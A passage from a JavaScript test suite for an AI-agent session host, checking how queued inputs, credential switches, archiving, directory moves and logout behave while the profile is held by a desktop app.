    BEGIN INSERT INTO held_route_writes VALUES (NEW.id, NEW.model, NEW.provider_id); END`);
  return () => sql.prepare('SELECT model, provider_id FROM held_route_writes WHERE id = ?').all(id);
}

test('profile hold: a credential switch to another source leaves the stored source intact', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'held-new-source';
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'work', text: 'long job' });
  const live = r.h.maker.getSession(id);
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-b' });
  assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the held running turn finishes');
  await settle();
  assert.deepEqual({ pending: r.selection.hasPendingCredentialSwitch(id), stored: r.row(id).provider_id,
    model: r.row(id).model, applied: r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied').map(e => e.payload.providerId) },
    { pending: true, stored: 'prov-a', model: 'big', applied: [] });
});

test('profile hold: a credential switch registered by a budget change waits when the running turn ends', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'held-budget';
  t.after(() => { appliedContextWindowBudgets.delete(id); pendingSessionContextWindowBudgetReconciles.delete(id); });
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'work', text: 'long job' });
  const live = r.h.maker.getSession(id);
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  await taskListUpdate(r)(id, { contextWindowBudget: 100_000 });
  assert.equal(r.selection.hasPendingCredentialSwitch(id), true, 'the budget edit registered a switch');
  const routeWrites = observeRouteUpdates(r, id);
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the held running turn finishes');
  await settle();
  assert.deepEqual({
    pending: r.selection.hasPendingCredentialSwitch(id),
    sameRuntime: r.h.maker.getSession(id) === live,
    routeWrites: routeWrites(),
    applied: r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied').map(e => e.payload.sessionId),
  }, { pending: true, sameRuntime: true, routeWrites: [], applied: [] });
});

test('runtime override: a task archived after a fallback and restored starts on its saved route', { timeout: 30_000 }, async t => {
  const r = await fallenBackTask(t, 'shelved');
  t.after(bindHostSessionRuntimeHooks(r.selection));
  const update = taskListUpdate(r);
  await update('shelved', { status: 'archived' });
  await update('shelved', { status: 'active' });
  assert.equal(r.row('shelved').status, 'active');
  assert.deepEqual(await startedOn(r, 'shelved', 'shelved-1'), { model: 'big', providerId: 'prov-a' });
});

test('runtime cleanup: a task archived with an unsent recovery note does not carry it after the restore', { timeout: 30_000 }, async t => {
  const gone = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-archived-gone-dir-'));
  rmSync(gone, { recursive: true, force: true });
  t.after(() => rmSync(gone, { recursive: true, force: true }));
  let r;
  r = await modelChangeRuntime(t, { queue: { statDirectory: undefined, readSession: async id => {
    const stored = r.row(id);
    return { id, status: stored.status, agentKind: 'claude-code', model: stored.model, workingDir: gone,
      providerId: stored.provider_id, permissionMode: 'ask', planModeEnabled: false };
  } } });
  t.after(bindHostSessionRuntimeHooks(r.selection));
  await r.createTask('noted');
  const refused = [];
  const waiting = [];
  const arrival = pattern => new Promise(resolve => { waiting.push({ pattern, resolve }); });
  const arrived = text => {
    for (const waiter of waiting.splice(0)) {
      if (waiter.pattern.test(text)) waiter.resolve(); else waiting.push(waiter);
    }
  };
  const create = r.h.maker.createSession;
  r.h.maker.createSession = async opts => {
    const session = await create(opts);
    const send = session.send;
    session.send = async (text, sendOpts = {}) => {
      const content = typeof text === 'string' ? text : text.content;
      if (refused.length > 0) {
        const result = await send(text, sendOpts);
        arrived(content);
        return result;
      }
      refused.push(content);
      arrived(content);
      return { accepted: false };
    };
    return session;
  };
  const refusedSend = arrival(/first$/);
  await r.h.queue.enqueue('noted', { clientId: 'noted-1', text: 'first' });
  await refusedSend;
  assert.match(refused[0], /^\[Working directory recovery\]/, 'the refused send carried the note');
  assert.equal(existsSync(gone), true, 'the directory was recreated');
  const update = taskListUpdate(r);
  await update('noted', { status: 'archived' });
  await update('noted', { status: 'active' });
  const secondSend = arrival(/second$/);
  await r.h.queue.enqueue('noted', { clientId: 'noted-2', text: 'second' });
  await secondSend;
  assert.ok(r.h.maker.sessions.get('noted').sent.some(text => /second$/.test(text)), 'the second message reached the engine');
  const sent = r.h.maker.sessions.get('noted').sent;
  assert.ok(sent.every(text => !text.includes('[Working directory recovery]')), `no send after the restore carries the old note: ${JSON.stringify(sent)}`);
});

for (const [agentKind, cold] of [['codex', false], ['codex', true], ['pi', false], ['pi', true]]) {
  test(`move: ${cold ? 'cold' : 'idle'} ${agentKind} releases executor state and starts in the new directory with a fresh context`, async t => {
    t = lifoCleanup(t);
    const workingDir = { current: '/tmp/move-from' };
    const h = createHarness({ readSession: async id => ({ id, status: 'active', agentKind, model: 'stored-model',
      workingDir: workingDir.current, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
    t.after(() => h.queue.dispose());
    const send = (clientId, count) => runDeviceLinkInvokeContext({ controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:enqueue' },
      () => h.queue.enqueue('move-idle', { clientId, text: clientId })).then(() => waitFor(() => h.maker.getSession('move-idle')?.sent.length === count));
    await send('first', 1);
    const old = h.maker.getSession('move-idle');
    assert.notEqual(old.sent[0], 'first', 'the first input carries the device note');
    old.emit({ type: 'done', data: {} });
    await waitFor(() => !h.queue.isTurnRunning('move-idle'));
    if (cold) h.maker.sessions.delete('move-idle');
    const released = [];
    const ports = createHostSessionMovePorts({ profileDir: '/nonexistent-profile', getMakerIfReady: () => h.maker,
      isTurnRunning: id => h.queue.isTurnRunning(id), closeRuntime: async id => { released.push(id); await h.queue.closeRuntime(id); }, publish: () => {} });
    assert.equal(await ports.move.closeIdleSessionForMove('move-idle', agentKind), true);
    assert.deepEqual(released, ['move-idle']);
    assert.equal(h.maker.getSession('move-idle'), null, 'the runtime is closed');
    workingDir.current = '/tmp/move-to';
    await send('second', 1);
    const next = h.maker.getSession('move-idle');
    assert.notEqual(next, old);
    assert.equal(next.workDir, '/tmp/move-to');
    assert.notEqual(next.sent[0], 'second', 'the new runtime\'s context gets the device note again');
    assert.match(String(next.sent[0]), /second/);
  });
}

function realClaudeQueue(t) {
  const handles = [];
  const agent = {
    capabilities: Object.fromEntries(['switchModel', 'effort', 'setPermissionModeMidSession', 'rewind', 'memory']
      .map(key => [key, { supported: false, reason: 'not-implemented' }]).concat([['permissionModes', []]])),
    startSession: async opts => {
      const output = Promise.withResolvers(), closed = Promise.withResolvers();
      const handle = { id: `native-claude-${handles.length}`, agentKind: 'claude-code', model: opts.model, closed: false,
        sent: 0, send: async () => { handle.sent += 1; }, steer: async () => {}, abort: async () => {},
        close: async () => { handle.closed = true; closed.resolve(); },
        deliver: text => output.resolve({ type: 'text', source: 'claude-code', data: { text } }),
        events: async function* () { const event = await Promise.race([output.promise, closed.promise]); if (event) yield event; await closed.promise; },
        getUsageSnapshot: () => undefined, setInteractionResolver: () => {} };
      handles.push(handle);
      return handle;
    },
    dispose: async () => {},
  };
  const rows = new Map();
  const storage = {
    create: async meta => { const row = { ...meta, createdAt: Date.now(), updatedAt: Date.now() }; rows.set(row.id, row); return row; },
    get: async id => rows.get(id) ?? null,
    list: async () => [...rows.values()],
    update: async (id, patch) => { const next = { ...rows.get(id), ...patch, updatedAt: Date.now() }; rows.set(id, next); return next; },
    compareAndClearSdkSessionId: async () => false,
    delete: async id => { rows.delete(id); },
  };
  const silent = { trace() {}, debug() {}, info() {}, warn() {}, error() {}, fatal() {}, child() { return silent; } };
  const maker = new Maker({ agents: { 'claude-code': agent }, storage, logger: silent });
  t.after(() => maker.shutdown());
  const h = createHarness({ getMaker: () => maker });
  return { maker, h, handles };
}

test('Worker archive settles a real partially delivered Session and preserves its queued input', async t => {
  const { h, handles } = realClaudeQueue(t);
  const id = 'archive-partial';
  await h.queue.enqueue(id, { clientId: 'started', text: 'long work' });
  await waitFor(() => handles[0]?.sent === 1);
  handles[0].deliver('Partial Worker output');
  await waitFor(() => h.events.some(e => e.type === 'text'));
  await h.queue.enqueue(id, { clientId: 'queued', text: 'later' });
  await h.queue.archiveWorkerRuntime(id, 'orca-archive', () => {});
  await h.queue.drainHistories();
  assert.deepEqual(h.persisted.filter(row => row.role === 'error').map(row => row.content.reason),
    ['orca_worker_archived_mid_turn']);
  assert.equal(handles[0].sent, 1);
  assert.equal(h.queue.hasPendingQueuedWork(id), true);
});

test('move: a Claude task in a turn keeps its handle and executor turn', { timeout: 30_000 }, async t => {
  const { maker, h, handles } = realClaudeQueue(t);
  await h.queue.enqueue('move-claude-turn', { clientId: 'c1', text: 'long work', model: 'stored-model' });
  await waitFor(() => handles[0]?.sent === 1);
  assert.equal(h.queue.isTurnRunning('move-claude-turn'), true);
  const ports = createHostSessionMovePorts({ profileDir: '/nonexistent-profile', getMakerIfReady: () => maker,
    isTurnRunning: id => h.queue.isTurnRunning(id), closeRuntime: id => h.queue.closeRuntime(id), publish: () => {} });
  assert.equal(await ports.move.closeIdleSessionForMove('move-claude-turn', 'cc'), false);
  assert.equal(handles[0].closed, false);
  assert.equal(h.queue.isTurnRunning('move-claude-turn'), true);

  await maker.closeSession('move-claude-turn');
  assert.equal(handles[0].closed, true);
  await waitFor(() => !h.queue.isTurnRunning('move-claude-turn') && !h.queue.projection('move-claude-turn').turnInProgress);
});


const HELD = 'HOST_PROFILE_IN_USE_BY_DESKTOP: held for this test';
const isHeldRefusal = error => error?.code === 'PRECONDITION_FAILED' && error.message === `[PRECONDITION_FAILED] ${HELD}`;

function durableHold(t) {
  t = lifoCleanup(t);
  const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-hold-'));
  const sqlite = new Database(path.join(root, 'queue.sqlite'));
  sqlite.exec(`CREATE TABLE IF NOT EXISTS messages(client_id TEXT, session_id TEXT, PRIMARY KEY(session_id, client_id));
    CREATE TABLE IF NOT EXISTS agent_input_queue_snapshots(session_id TEXT PRIMARY KEY, payload TEXT NOT NULL, updated_at INTEGER NOT NULL);
    CREATE TABLE IF NOT EXISTS sessions(id TEXT PRIMARY KEY, active_turn_started_at INTEGER, last_turn_ended_at INTEGER, provider_id TEXT);
    INSERT OR IGNORE INTO sessions(id) VALUES ('held')`);
  setCurrentDbClient({ drizzle: drizzle(sqlite) }, 'isolated-test');
  t.after(() => { clearCurrentDbClient(); sqlite.close(); rmSync(root, { recursive: true, force: true }); });
  const record = (id, clientId) => sqlite.prepare('INSERT OR IGNORE INTO messages(session_id,client_id) VALUES (?,?)').run(id, clientId);
  const h = createHarness({
    markStarted: markSessionTurnStartedDurable,
    markEnded: async (id, at) => { markSessionTurnEnded(id, at); await drainSessionActiveTurnWrites(id); },
    persistQueueSnapshot: saveAgentInputQueueSnapshot, loadQueueSnapshot: loadAgentInputQueueSnapshot,
    getPersistedClientIds: getPersistedInputClientIds,
    persistMessage: async (id, row) => { if (row.role === 'user') record(id, row.clientId); },
  });
  t.after(() => h.queue.dispose());
  return { ...h, record };
}

test('profile hold: every new send is refused, typed; the running turn ends; nothing queued starts', async t => {
  const h = durableHold(t);
  await h.queue.enqueue('held', { clientId: 'running', text: 'long job' });
  await waitFor(() => h.maker.sessions.get('held')?.sent.length === 1);
  await h.queue.enqueue('held', { clientId: 'queued', text: 'next job' });
  h.queue.holdForDesktop(HELD);
  assert.equal(h.queue.isHeldForDesktop(), true);
  await assert.rejects(h.queue.enqueue('held', { clientId: 'new', text: 'more' }), isHeldRefusal);
  await assert.rejects(h.queue.steer('held', { clientId: 'steer', text: 'also this' }), isHeldRefusal);
  await assert.rejects(h.queue.resume('held'), isHeldRefusal);
  await assert.rejects(h.queue.retryLastError('held'), isHeldRefusal);
  await assert.rejects(h.queue.schedulerQueue().enqueuePrompt({ sessionId: 'held' }), isHeldRefusal);
  await assert.rejects(h.queue.enqueue('other', { clientId: 'first', text: 'hello' }), isHeldRefusal);
  const writes = [];
  const response = Object.assign(new EventEmitter(), { writableEnded: false, headersSent: false,
    writeHead() { this.headersSent = true; }, write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); } });
  const chat = createChatHandler({ events: createEventHub(), readSession: async id => ({ id, status: 'active' }),
    enqueue: (id, input) => h.queue.enqueue(id, input), inputStatus: (id, clientId) => h.queue.inputStatus(id, clientId) });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: 'held', clientId: 'chat', prompt: 'via chat' }))]), response);
  assert.ok(writes.some(chunk => chunk.includes(`[PRECONDITION_FAILED] ${HELD}`)), 'the stream says why');
  assert.deepEqual((await h.queue.enqueue('held', { clientId: 'queued', text: 'next job' })).pendingQueue.map(i => i.clientId), ['queued']);
  assert.equal(await h.queue.releaseDesktopHold(), false, 'not while a turn runs');
  await assert.rejects(h.queue.updateText('held', 'queued', 'next job, edited'), isHeldRefusal);
  await assert.rejects(h.queue.updateContent('held', 'queued', { text: 'edited' }), isHeldRefusal);
  await assert.rejects(h.queue.remove('held', 'queued'), isHeldRefusal);
  await assert.rejects(h.queue.move('held', 'queued', 0), isHeldRefusal);

  const session = h.maker.sessions.get('held');
  session.emit({ type: 'done', data: {} });
  await settleUntil(() => !h.queue.isTurnRunning('held'), 'the held turn finished');
  await settle();
  assert.deepEqual(session.sent, ['long job'], 'the queued input does not start');
  const projection = h.queue.projection('held');
  assert.deepEqual(projection.pendingQueue.map(i => i.clientId), ['queued']);
  assert.deepEqual(projection.queueInteractionLocks.filter(lock => [PROFILE_HOLD_LOCK, 'execution-pause'].includes(lock)).sort(),
    ['execution-pause', PROFILE_HOLD_LOCK].sort(), 'both locks, so the window can show why');
});

test('profile hold: the desktop answered one queued input meanwhile; reopened, the Host sends only the other', async t => {
  const h = durableHold(t);
  await h.queue.enqueue('held', { clientId: 'running', text: 'long job' });
  await waitFor(() => h.maker.sessions.get('held')?.sent.length === 1);
  await h.queue.enqueue('held', { clientId: 'answered', text: 'the desktop sends this' });
  await h.queue.enqueue('held', { clientId: 'waiting', text: 'still waiting' });
  h.queue.holdForDesktop(HELD);
  h.maker.sessions.get('held').emit({ type: 'done', data: {} });
  await settleUntil(() => !h.queue.isTurnRunning('held'), 'the held turn finished before the desktop writes');
  h.record('held', 'answered');
  await saveAgentInputQueueSnapshot('held', (await loadAgentInputQueueSnapshot('held')).filter(i => i.clientId !== 'answered'));
  assert.equal(await h.queue.releaseDesktopHold(), true);
  assert.equal(h.queue.isHeldForDesktop(), false);
  const reopened = await h.queue.getProjection('held');
  assert.deepEqual(reopened.pendingQueue.map(i => i.clientId), ['waiting'], 'the queue comes from the database');
  await h.queue.resume('held');
  await waitFor(() => h.maker.sessions.get('held')?.sent.length === 1);
  assert.deepEqual(h.maker.sessions.get('held').sent, ['still waiting']);
});

test('profile hold: a failed release keeps the reply for the next release to save', async t => {
  const id = 'held-reply';
  let diskFull = true;
  const saved = [];
  const h = createHarness({ persistMessage: async (_id, message) => {
    if (message.role === 'assistant' && diskFull) throw new Error('disk full');
    saved.push(message);
  } });
  t.after(async () => { diskFull = false; await h.queue.dispose(); });

  await enqueue(h, id, { clientId: 'one', text: 'run once' });
  const session = h.maker.getSession(id);
  session.emit({ type: 'text', data: { text: 'the original reply', isFinal: true } });
  session.emit({ type: 'done' });
  await waitFor(() => !h.queue.isTurnRunning(id));
  assert.equal(h.queue.projection(id).error, 'disk full');

  h.queue.holdForDesktop(HELD);
  await assert.rejects(h.queue.releaseDesktopHold(), /Failed to drain task persistence/);
  assert.equal(h.queue.isHeldForDesktop(), true);
  const service = createHostService({ profileHold: h.queue.profileHoldReason });
  const reason = h.queue.profileHoldReason();
  assert.equal(reason.code, 'PRECONDITION_FAILED');
  assert.equal(reason.reason, 'HOST_PROFILE_RELEASE_FAILED');
  assert.doesNotMatch(reason.message, /disk full|HOST_PROFILE_IN_USE_BY_DESKTOP/);
  const writeRefusal = { code: reason.code, message: `[${reason.code}] ${reason.message}` };
  await assert.rejects(service('/api/input/enqueue'), writeRefusal);
  await assert.rejects(h.queue.enqueue(id, { clientId: 'two', text: 'blocked until storage recovers' }), writeRefusal);
  const paused = await h.queue.getProjection(id);
  assert.equal(paused.queuePaused, true);
  assert.equal(paused.error, reason.message);
  await assert.rejects(h.queue.releaseDesktopHold(), /Failed to drain task persistence/, 'an unsuccessful retry keeps the queue held');
  diskFull = false;
  assert.equal(await h.queue.releaseDesktopHold(), true);
  assert.equal(h.queue.profileHoldReason(), null);
  assert.deepEqual(saved.filter(row => row.role === 'assistant').map(row => row.content), ['the original reply']);
  assert.deepEqual(session.sent, ['run once']);
});

test('profile hold: release retry restores the durable queue after a failed snapshot write', async t => {
  const id = 'held-snapshot';
  let saved = [];
  let fail = true;
  const h = createHarness({
    loadQueueSnapshot: async () => saved,
    persistQueueSnapshot: async (_id, items) => {
      if (fail) throw new Error('disk full');
      saved = items;
    },
  });
  t.after(() => h.queue.dispose());

  await assert.rejects(h.queue.enqueue(id, { clientId: 'not-saved', text: 'not saved' }), /disk full/);
  h.queue.holdForDesktop(HELD);
  await assert.rejects(h.queue.releaseDesktopHold(), /Failed to drain task persistence/);
  fail = false;
  saved = [{ clientId: 'desktop', text: 'from the desktop', persistedContent: 'from the desktop',
    model: 'stored-model', workingDir: '/tmp', effort: '', permissionMode: 'ask',
    chatMessage: { clientId: 'desktop', role: 'user', content: 'from the desktop' },
    createOpts: { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp' } }];
  assert.equal(await h.queue.releaseDesktopHold(), true);
  assert.deepEqual((await h.queue.getProjection(id)).pendingQueue.map(item => item.clientId), ['desktop']);
  assert.deepEqual(saved.map(item => item.clientId), ['desktop']);
});

test('profile hold: a real desktop and an owner stop keep the original queue error', async t => {
  for (const cause of ['desktop returned', 'owner stopping']) {
    await t.test(cause, async () => {
      const id = 'closing-held-task';
      const raw = 'fixture queue write failed /private/test-only';
      let writable = false;
      const h = createHarness({ persistQueueSnapshot: async () => {
        if (!writable) throw new Error(raw);
      } });
      try {
        await assert.rejects(h.queue.enqueue(id, { clientId: 'failed', text: 'queued' }), { message: raw });
        h.queue.holdForDesktop(HELD);
        assert.equal(h.queue.projection(id).error, raw);
        await assert.rejects(h.queue.releaseDesktopHold(), /Failed to drain task persistence/);
        assert.doesNotMatch(h.queue.projection(id).error, /private/);
        if (cause === 'desktop returned') h.queue.holdForDesktop(HELD);
        else h.queue.beginStop();
        assert.equal(h.queue.projection(id).error, raw, cause);
      } finally {
        writable = true;
        await h.queue.dispose();
      }
    });
  }
});

test('profile hold: a durable queue restored while held stays unsent, and resume is refused', async t => {
  const h = durableHold(t);
  await saveAgentInputQueueSnapshot('held', [{ clientId: 'saved', text: 'saved work', persistedContent: 'saved work',
    model: 'stored-model', workingDir: '/tmp', effort: '', permissionMode: 'ask',
    chatMessage: { clientId: 'saved', role: 'user', content: 'saved work' },
    createOpts: { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp' } }]);
  h.queue.holdForDesktop(HELD);
  const restored = await h.queue.getProjection('held');
  assert.deepEqual(restored.pendingQueue.map(i => i.clientId), ['saved']);
  assert.ok(restored.queueInteractionLocks.includes(PROFILE_HOLD_LOCK) && restored.queueInteractionLocks.includes('execution-pause'),
    'a task first read while held is held too');
  await assert.rejects(h.queue.resume('held'), isHeldRefusal);
  await settle();
  assert.equal(h.maker.sessions.size, 0, 'nothing started');
});

test('profile hold: an interrupted turn waiting for its automatic resume is not resumed', async t => {
  const r = await resumeHarness(t);
  await r.interrupt();
  r.h.queue.holdForDesktop(HELD);
  for (let i = 0; i < 60; i += 1) { t.mock.timers.tick(500); await settle(5); }
  assert.equal(r.session.sent.length, 1, 'no automatic resume while held');
  assert.deepEqual(r.h.queue.projection('r').pendingQueue, [], 'and no hidden continuation is queued (or saved)');
  await settle();
  assert.equal(r.errorRows().length, 1, 'the interruption is written to its history, once');
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('profile hold: a silent stop decided while held settles without a continuation', async t => {
  const r = await silentStopHarness(t);
  await r.turn('half done');
  r.h.queue.holdForDesktop(HELD);
  await r.decide();
  await settleUntil(() => r.response.writableEnded, 'the stream ends');
  assert.equal(r.session.sent.length, 1, 'no continuation while held');
  assert.ok(r.streamed().some(e => e.type === 'input_receipt' && e.status === 'recorded'));
  assert.equal(r.h.queue.projection('s').turnInProgress, false);
});

test('a retry due during a queue write records the interruption without a retry or banner', async t => {
  const write = Promise.withResolvers();
  let writing = false;
  const r = await resumeHarness(t, { persistQueueSnapshot: async (_id, snapshot) => {
    if (snapshot.some(item => item.text === 'edited tail')) {
      writing = true;
      await write.promise;
    }
  } });
  try {
    await r.h.queue.enqueue('r', { clientId: 'tail', text: 'later' });
    await r.interrupt();
    assert.ok(r.h.queue.projection('r').autoResumePending);
    const editing = r.h.queue.updateText('r', 'tail', 'edited tail');
    await settleUntil(() => writing, 'the edited snapshot reached persistence');
    t.mock.timers.tick(30_000);
    await settle();
    assert.equal(r.errorRows().length, 1);
    assert.equal(r.h.queue.projection('r').error, null);
    assert.deepEqual(r.session.sent, ['long job']);
    write.resolve();
    await editing;
    t.mock.timers.tick(30_000);
    await settle();
    assert.equal(r.session.sendOptions.some(options => options.turnAttemptToken != null), false);
    assert.equal(r.errorRows().length, 1);
  } finally {
    write.resolve();
    t.mock.timers.reset();
    await r.h.queue.dispose();
  }
});

test('a stopped subscription-limited startup rejects the chat input without taking over the retry', async t => {
  const hub = createEventHub();
  const h = createHarness({ hub });
  t.after(() => h.queue.dispose());
  const failure = new Error('[SUBSCRIPTION_ACCOUNT_LIMITED] waiting for reset');
  let starts = 0;
  h.maker.createSession = async () => { starts++; throw new AgentStartupStoppedError(failure); };
  const writes = [];
  const response = Object.assign(new EventEmitter(), { writableEnded: false, headersSent: false,
    writeHead() { this.headersSent = true; }, write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); } });
  const chat = createChatHandler({ events: hub, readSession: async id => ({ id, status: 'active' }),
    enqueue: (id, input) => h.queue.enqueue(id, input), inputStatus: (id, clientId) => h.queue.inputStatus(id, clientId) });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: 'limited', clientId: 'original', prompt: 'run' }))]), response);
  await waitFor(() => response.writableEnded);
  const events = writes.filter(chunk => chunk.startsWith('data:')).map(chunk => JSON.parse(chunk.slice(5)));
  assert.ok(events.some(e => e.type === 'input_receipt' && e.clientId === 'original' && e.status === 'interrupted'));
  const projection = h.queue.projection('limited');
  assert.match(projection.error, /SUBSCRIPTION_ACCOUNT_LIMITED/);
  assert.equal(projection.autoResumePending ?? null, null);
  assert.equal(starts, 1);
  assert.equal(h.persisted.some(row => row.role === 'user'), false);
});

test('profile hold: a usage-limit continuation that comes due is not sent', async () => {
  const sent = [];
  const coordinator = new AgentInputCoordinator({
    sendToAgent: async (_id, item) => { sent.push(item.text ?? item.content); return 'accepted'; },
    steerToAgent: async () => {}, abortSession: async () => {},
    isTurnRunning: () => false, getTurnGeneration: () => 0, hasPendingInteraction: () => false,
    getAgentKind: () => 'claude-code', getSdkSessionId: async () => undefined,
    hasAssistantProgressAfter: async () => false, createUserMessage: async () => undefined,
    touchUserSend: async () => {}, emitProjection: () => {},
  });
  const item = { clientId: 'quota', text: 'original work', persistedContent: 'original work', model: 'm', effort: '',
    permissionMode: 'ask', workingDir: '/tmp', chatMessage: { clientId: 'quota', role: 'user', content: 'original work' },
    createOpts: { agentKind: 'claude-code', model: 'm', workingDir: '/tmp' } };
  const info = { reason: USAGE_LIMIT_RESET_AUTO_RESUME_REASON, attempt: 1, maxAttempts: 3, sessionTotal: 0 };
  const token = coordinator.restoreUsageLimitRecovery('quota-task',
    { kind: 'active-turn', item, error: 'weekly limit' }, coordinator.getGeneration('quota-task'));
  assert.ok(coordinator.armUsageLimitWait('quota-task', token, Date.now() + 60_000));
  holdTaskForProfile(coordinator, 'quota-task');
  await coordinator.continueAfterUsageLimitReset('quota-task', token, info);
  await settle();
  assert.deepEqual(sent, [], 'held: not sent');
});

async function boundaryTask(t, id) {
  ensureUnitOwner();
  await new OwnerSessionStorage({ db: () => getCurrentDbClientSnapshot().client }).create({
    id, title: 'Owner boundary fixture', agentKind: 'claude-code', model: 'stored-model', providerId: 'xd', workDir: process.cwd() });
  const ended = [];
  const hub = createEventHub();
  const h = createHarness({
    hub,
    markStarted: markSessionTurnStartedDurable,
    markEnded: async (sessionId, at) => { ended.push(sessionId); markSessionTurnEnded(sessionId, at); await drainSessionActiveTurnWrites(sessionId); },
  });
  t.after(() => h.queue.dispose());
  const boundary = createOwnerBoundaryStop({ beginStop: () => h.queue.beginStop() });
  const markers = () => getCurrentDbClientSnapshot().client.queryOne(
    'SELECT active_turn_started_at AS startedAt, last_turn_ended_at AS endedAt FROM sessions WHERE id = ?', [id]);
  const errorRows = () => h.persisted.filter(row => row.sessionId === id && row.role === 'error');
  const interruptedAtNextStart = async () => {
    const boot = getSessionInterruptionBootAt();
    _setBootAtMsForTests(Date.now() + 1);
    try { return (await listInterruptedPendingRows()).map(row => row.sessionId).includes(id); }
    finally { _setBootAtMsForTests(boot); }
  };
  const startTurn = async (clientId = `${id}-input`) => {
    await h.queue.enqueue(id, { clientId, text: 'long job' });
    await waitFor(() => h.maker.sessions.get(id)?.sent.length === 1);
    await drainSessionActiveTurnWrites(id);
    return h.maker.sessions.get(id);
  };
  return { h, hub, boundary, ended, markers, errorRows, interruptedAtNextStart, startTurn };
}

const failRunningTurn = async session => {
  session.emit({ type: 'error', data: { message: 'torn down under the turn', isTerminal: true } });
  await settle();
};

const signOutStore = () => {
  const records = new Map([[AUTH_SESSION_KEY, serializeAuthSessionRecord('global', 'boundary-refresh')]]);
  return { records, store: { read: key => records.get(key) ?? null, write: (key, value) => records.set(key, value), remove: key => records.delete(key) } };
};

test('owner boundary, logout: the running turn stops before the revoke, stays interrupted with no error row, and a failed revoke still signs out', async t => {
  const b = await boundaryTask(t, 'boundary-logout');
  const session = await b.startTurn();
  const { records, store } = signOutStore();
  const { result, errors } = await runOwnerBoundary(b.boundary, {
    beforeDispose: async () => {},
    dispose: () => b.h.queue.dispose(),
    afterDispose: () => logoutHostSession({ store,
      refresh: async () => { await failRunningTurn(session); return { accessToken: 'boundary-access' }; },
      logout: async () => { throw new Error('revoke unavailable'); } }),
  });
  assert.deepEqual(errors, [], 'a failed revoke does not fail the logout');
  assert.equal(result.signedOut, true);
  assert.equal(result.serverRevoked, false);
  assert.equal(records.has(AUTH_SESSION_KEY), false, 'signed out locally');
  assert.equal(session.aborted, 1, 'stopped before the revoke');
  assert.deepEqual(b.errorRows(), [], 'the revoke reached no running turn');
  assert.deepEqual(b.ended, []);
  const markers = await b.markers();
  assert.equal(typeof markers.startedAt, 'number');
  assert.equal(markers.endedAt, null);
  assert.equal(await b.interruptedAtNextStart(), true);
});

test('owner boundary: a silent stop decided after the boundary began sends no continuation, and the turn ends', async t => {
  const id = 'boundary-silent-stop';
  const b = await boundaryTask(t, id);
  const session = await b.startTurn();
  t.mock.timers.enable({ apis: ['setTimeout', 'Date'], now: Date.now() });
  t.after(() => t.mock.timers.reset());
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  session.emit({ type: 'text', data: { text: 'half done', isFinal: true }, ...stamp });
  session.emit({ type: 'status', data: { isRunning: false }, ...stamp });
  session.emit({ type: 'done', data: { silentStop: true }, ...stamp });
  await settle();
  const release = b.boundary.begin();
  t.after(release);
  t.mock.timers.tick(SILENT_STOP_DECISION_DELAY_MS);
  await settleUntil(() => !b.h.queue.projection(id).turnInProgress, 'the turn ends');
  assert.equal(session.sent.length, 1, 'no continuation once the boundary began');
  await drainSessionActiveTurnWrites(id);
  assert.equal((await b.markers()).endedAt, null, 'no turn end is written');
  assert.equal(await b.interruptedAtNextStart(), true, 'it is an interrupted task at the next start');
});

test('owner boundary: a silent-stop continuation that is running counts as a running turn until it ends', async t => {
  const id = 'boundary-silent-continuation';
  const b = await boundaryTask(t, id);
  const session = await b.startTurn();
  t.mock.timers.enable({ apis: ['setTimeout', 'Date'], now: Date.now() });
  t.after(() => t.mock.timers.reset());
  const emitTurn = done => {
    const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
    session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
    session.emit({ type: 'text', data: { text: 'some work', isFinal: true }, ...stamp });
    session.emit({ type: 'status', data: { isRunning: false }, ...stamp });
    session.emit({ ...done, ...stamp });
  };
  emitTurn({ type: 'done', data: { silentStop: true } });
  await settle();
  t.mock.timers.tick(SILENT_STOP_DECISION_DELAY_MS);
  await settleUntil(() => session.sent.length === 2, 'the continuation is sent');
  await drainSessionActiveTurnWrites(id);
  assert.equal((await b.markers()).endedAt, null, 'no end while the continuation runs');
  assert.equal(await b.interruptedAtNextStart(), true, 'a crash now leaves an interrupted task');
  emitTurn({ type: 'done', data: {} });
  await settleUntil(() => !b.h.queue.projection(id).turnInProgress, 'the turn ends');
  await drainSessionActiveTurnWrites(id);
  assert.equal(typeof (await b.markers()).endedAt, 'number', 'the end is written once the continuation ends');
  assert.equal(await b.interruptedAtNextStart(), false);
});

